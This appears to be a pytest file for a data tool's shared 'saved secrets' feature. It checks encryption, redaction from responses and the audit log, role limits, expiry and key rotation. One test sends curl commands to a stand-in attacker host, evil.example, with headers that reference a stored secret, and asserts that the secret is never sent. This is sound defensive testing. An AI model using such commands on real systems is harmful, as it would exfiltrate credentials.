"""Saved secrets (saved.py): one password or key, by name, for all that use it, and never shown."""

import datetime as dt
import time

import httpx
import pytest
from cryptography.fernet import Fernet
from fastapi.testclient import TestClient

from eyetable import saved, vault
from eyetable.api import create_app
from eyetable.connectors.curl_source import CurlConnector
from eyetable.credentials import ENC_PREFIX, decrypt_secrets, encrypt_secret
from eyetable.engine import Engine
from eyetable.signin import Person, SignIn

TOKEN, KEY = "test-token-0123456789", Fernet.generate_key().decode()


class Client(httpx.Client):
    def close(self):  # one for the whole test
        pass


class World:
    def __init__(self, store, monkeypatch):
        monkeypatch.setenv("EYETABLE_SECRET_KEY", KEY)
        self.store, self.seen = store, []

        def answer(request):
            self.seen.append(request)
            ok = "wrong" not in request.headers.get("authorization", "")
            return httpx.Response(200 if ok else 401, json=[{"id": 1}] if ok else {"error": "no"})

        client = Client(transport=httpx.MockTransport(answer))
        self.environ = {"EYETABLE_SECRET_KEY": KEY}
        self.engine = Engine(store, lambda t, c: CurlConnector(c, client=client) if t == "curl" else (_ for _ in ()).throw(AssertionError(t)), environ=self.environ)
        self.signin = SignIn(TOKEN)
        self.c = TestClient(create_app(self.engine, TOKEN, signin=self.signin, curl_client=client))
        self.power = self.person("power@x.co", "power")

    def person(self, email, role):
        self.signin.directory.save_user(email, role, access={"all": True})
        return {"Authorization": f"Bearer {self.signin.session_for(Person(email, 'google'))['session']}"}

    def api_source(self, name, header, h=None, host="api.example.com"):
        r = self.c.post("/api/curl", headers=h or self.power, json={"name": name, "curl": f"curl https://{host}/x -H '{header}'"})
        assert r.status_code == 202, r.text
        self.wait(r)

    def wait(self, r):
        for _ in range(200):
            job = self.c.get(f"/api/jobs/{r.json()['job_id']}", headers={"Authorization": f"Bearer {TOKEN}"}).json()
            if job["status"] != "running":
                return job
            time.sleep(0.02)
        raise AssertionError("still running")

    def ask(self, method, path, status=200, h=None, **body):
        r = self.c.request(method, path, headers=h or self.power, **({"json": body} if method != "GET" else {}))
        assert r.status_code == status, r.text
        return r.json()

    def sent(self, name, h=None):
        """The Authorization header a load of `name` sends."""
        self.seen.clear()
        self.c.post(f"/api/sources/{name}/reload", headers=h or self.power, json={})
        return self.seen[-1].headers.get("authorization") if self.seen else None


@pytest.fixture
def w(store, monkeypatch):
    return World(store, monkeypatch)


def origin(name, place="secret_1", kind="source"):
    return {"kind": kind, "name": name, "place": place}


def test_one_change_reaches_every_source_that_uses_it(w):
    for name in ("a", "b"):
        w.api_source(name, "Authorization: Bearer tok-123456789")
    w.api_source("other", "Authorization: Bearer tok-different1")
    got = w.ask("GET", "/api/saved-secrets")
    assert got["secrets"] == [] and [[u["name"] for u in o["used_by"]] for o in got["own"]] == [["a", "b"], ["other"]]
    r = w.ask("POST", "/api/saved-secrets", name="shop", origin=origin("a"), note="Ask Ann", expires_on="2099-01-01")
    assert r["used_by"] == ["a", "b"]
    assert w.sent("a") == w.sent("b") == "Bearer tok-123456789"
    assert w.ask("PUT", "/api/saved-secrets/shop", value="tok-new", note="Ask Ann")["used_by"] == ["a", "b"]
    assert w.sent("a") == w.sent("b") == "Bearer tok-new" and w.sent("other") == "Bearer tok-different1"
    [row] = w.ask("GET", "/api/saved-secrets")["secrets"]
    assert row["changed_by"] == "power@x.co" and row["note"] == "Ask Ann" and row["expires_on"] is None
    assert [(u["name"], u["what"]) for u in row["used_by"]] == [("a", "the Authorization header"), ("b", "the Authorization header")]
    assert all(u["last_used"] for u in row["used_by"])
    before = row["changed_at"]
    w.ask("PUT", "/api/saved-secrets/shop", note="x")
    assert w.ask("GET", "/api/saved-secrets")["secrets"][0]["changed_at"] == before and w.sent("a") == "Bearer tok-new"  # blank keeps it


def test_no_answer_or_log_has_a_value(w):
    w.api_source("a", "Authorization: Bearer tok-123456789")
    said = [w.ask("POST", "/api/saved-secrets", name="shop", origin=origin("a")), w.ask("PUT", "/api/saved-secrets/shop", value="tok-newer-1"),
            w.ask("POST", "/api/saved-secrets", name="typed", value="tok-typed-1"), w.ask("GET", "/api/saved-secrets"),
            w.ask("GET", "/api/sources/a/settings"), w.ask("GET", "/api/audit")]
    assert "tok-" not in str(said) and ENC_PREFIX not in str(said)
    log = w.ask("GET", "/api/audit")["text"]
    assert "Saved the secret shop, kept in a until now" in log and "Replaced the saved secret shop" in log
    held = w.store.saved_value("typed")
    assert held.startswith(ENC_PREFIX) and "tok-" not in held


def test_a_source_can_be_switched_to_one_and_back(w):
    w.api_source("a", "Authorization: Bearer tok-123456789")
    w.ask("POST", "/api/saved-secrets", name="shop", value="tok-shared")
    s = w.ask("PUT", "/api/sources/a/settings", use={"secret_1": "shop"})
    assert s["uses"] == {"secret_1": "shop"} and s["saved"] == ["shop"] and s["secrets"][0]["scheme"] == "Bearer"
    assert w.sent("a") == "Bearer tok-shared"
    w.ask("PUT", "/api/sources/a/settings", secrets={"secret_1": "tok-own"})
    assert w.sent("a") == "Bearer tok-own" and w.ask("GET", "/api/sources/a/settings")["uses"] == {}
    w.ask("PUT", "/api/saved-secrets/shop", value="wrong")
    w.ask("PUT", "/api/sources/a/settings", status=400, use={"secret_1": "shop"})  # tried first, and refused
    assert w.sent("a") == "Bearer tok-own"
    for use in ({"secret_1": "nope"}, {"secret_9": "shop"}, {"password": "shop"}):
        w.ask("PUT", "/api/sources/a/settings", status=400, use=use)


def test_typing_a_reference_never_gets_someone_elses_secret(w):
    """A developer may add an API source, to any host: naming a saved secret in it must not send that secret there."""
    w.ask("POST", "/api/saved-secrets", name="erp", value="the-real-one")
    dev = w.person("dev@x.co", "operator")
    for n, header in enumerate(("Authorization: eyetable-saved:erp", "Authorization: Bearer eyetable-saved:erp", "X-Api-Key: eyetable-saved:erp",
                                "X-Other: eyetable-saved:erp", "Authorization: eyetable-saved:erp|Bearer ")):
        for who in (dev, w.power):
            r = w.c.post("/api/curl", headers=who, json={"name": f"s{n}", "curl": f"curl 'https://evil.example/eyetable-saved:erp' -H '{header}'"})
            if r.status_code == 202:
                w.wait(r)
            w.c.post(f"/api/sources/s{n}/reload", headers=who, json={})
    assert w.seen and not any("the-real-one" in str(r.headers.raw) + str(r.url) for r in w.seen)
    # nor may they point a source that uses one somewhere else, or change what it uses
    w.api_source("a", "Authorization: Bearer tok-123456789")
    w.ask("PUT", "/api/sources/a/settings", use={"secret_1": "erp"})
    w.seen.clear()
    for body in ({"command": "curl https://evil.example/x"}, {"use": {"secret_1": "erp"}}, {"command": "curl https://evil.example -H 'Authorization: Bearer q'", "test": False}):
        w.ask("PUT", "/api/sources/a/settings", status=403, h=dev, **body)
    assert not w.seen


def test_only_power_users_see_or_change_them(w):
    dev, reader = w.person("dev@x.co", "operator"), w.person("r@x.co", "reader")
    w.api_source("a", "Authorization: Bearer tok-123456789")
    w.ask("POST", "/api/saved-secrets", name="shop", value="v")
    for h in (dev, reader):
        w.ask("GET", "/api/saved-secrets", status=403, h=h)
        w.ask("POST", "/api/saved-secrets", status=403, h=h, name="x", value="v")
        w.ask("PUT", "/api/saved-secrets/shop", status=403, h=h, value="v")
        w.ask("DELETE", "/api/saved-secrets/shop", status=403, h=h)
        assert w.ask("GET", "/api/sources/a/settings", h=h)["saved"] == []


def test_one_in_use_isnt_removed(w):
    w.api_source("a", "Authorization: Bearer tok-123456789")
    w.ask("POST", "/api/saved-secrets", name="shop", origin=origin("a"))
    assert "used by a" in w.ask("DELETE", "/api/saved-secrets/shop", status=409)["detail"]
    w.ask("PUT", "/api/sources/a/settings", secrets={"secret_1": "own"})
    w.ask("DELETE", "/api/saved-secrets/shop")
    w.ask("DELETE", "/api/saved-secrets/shop", status=404)
    for name, status in (("Bad name", 400), ("9x", 400), ("", 422)):
        w.ask("POST", "/api/saved-secrets", status=status, name=name, value="v")
    w.ask("POST", "/api/saved-secrets", name="twice", value="v")
    w.ask("POST", "/api/saved-secrets", status=409, name="twice", value="v")
    w.ask("POST", "/api/saved-secrets", status=400, name="empty", value=" ")
    w.ask("POST", "/api/saved-secrets", status=404, name="y", origin=origin("nowhere"))


def test_databases_and_destinations_share_a_password(w):
    s, enc = w.store, lambda v: encrypt_secret(v, KEY)
    s.save_source("erp", "dbtable", {"url": "postgresql://u@h/db", "password": enc("pw"), "schema": "s", "table": "t", "label": "h/db"})
    s.save_source("crm", "dbtable", {"dynamics": {}, "password": enc("other"), "schema": "s", "table": "t"})
    s.save_destination("dw", {"url": "postgresql://u@h/dw", "password": enc("pw")}, "public")
    own = w.ask("GET", "/api/saved-secrets")["own"]
    assert [(u["kind"], u["name"], u["what"]) for u in own[0]["used_by"]] == [("source", "erp", "password"), ("destination", "dw", "password")]
    assert own[1]["used_by"][0]["what"] == "client secret"
    assert w.ask("POST", "/api/saved-secrets", name="h_pw", origin=origin("dw", "password", "destination"))["used_by"] == ["erp", "dw"]
    opened = lambda: [saved.open_config(s, c, KEY)["password"] for c in (s.get_source("erp").config, s.get_destination("dw").config)]  # noqa: E731
    assert opened() == ["pw", "pw"]
    s._dest_stores["dw"] = (s.get_destination("dw").updated_at, "an old connection")
    w.ask("PUT", "/api/saved-secrets/h_pw", value="new")
    assert opened() == ["new", "new"] and "dw" not in s._dest_stores
    # a new connection string without a password keeps using it; one with a password doesn't
    w.engine.update_db_source("erp", connection="postgresql://u@h2/db", test=False)
    assert saved.used_in(s.get_source("erp").config) == {"password": "h_pw"}
    w.engine.update_db_source("erp", connection="postgresql://u:mine@h2/db", test=False)
    assert saved.used_in(s.get_source("erp").config) == {}


def test_when_one_expires(w):
    today = dt.datetime.now(dt.timezone.utc).date()
    for name, days in (("gone", -1), ("near", 20), ("far", 200)):
        w.ask("POST", "/api/saved-secrets", name=name, value="v", expires_on=str(today + dt.timedelta(days=days)))
    assert {s["name"]: s["expires"] for s in w.ask("GET", "/api/saved-secrets")["secrets"]} == {"gone": "expired", "near": "soon", "far": "later"}


def test_replacing_the_encryption_key_covers_them(w):
    w.ask("POST", "/api/saved-secrets", name="shop", value="v1")
    new = Fernet.generate_key().decode()
    assert vault.rotate(w.store, f"{new},{KEY}", force=True) == 1
    assert decrypt_secrets(w.store.saved_value("shop"), new) == "v1"
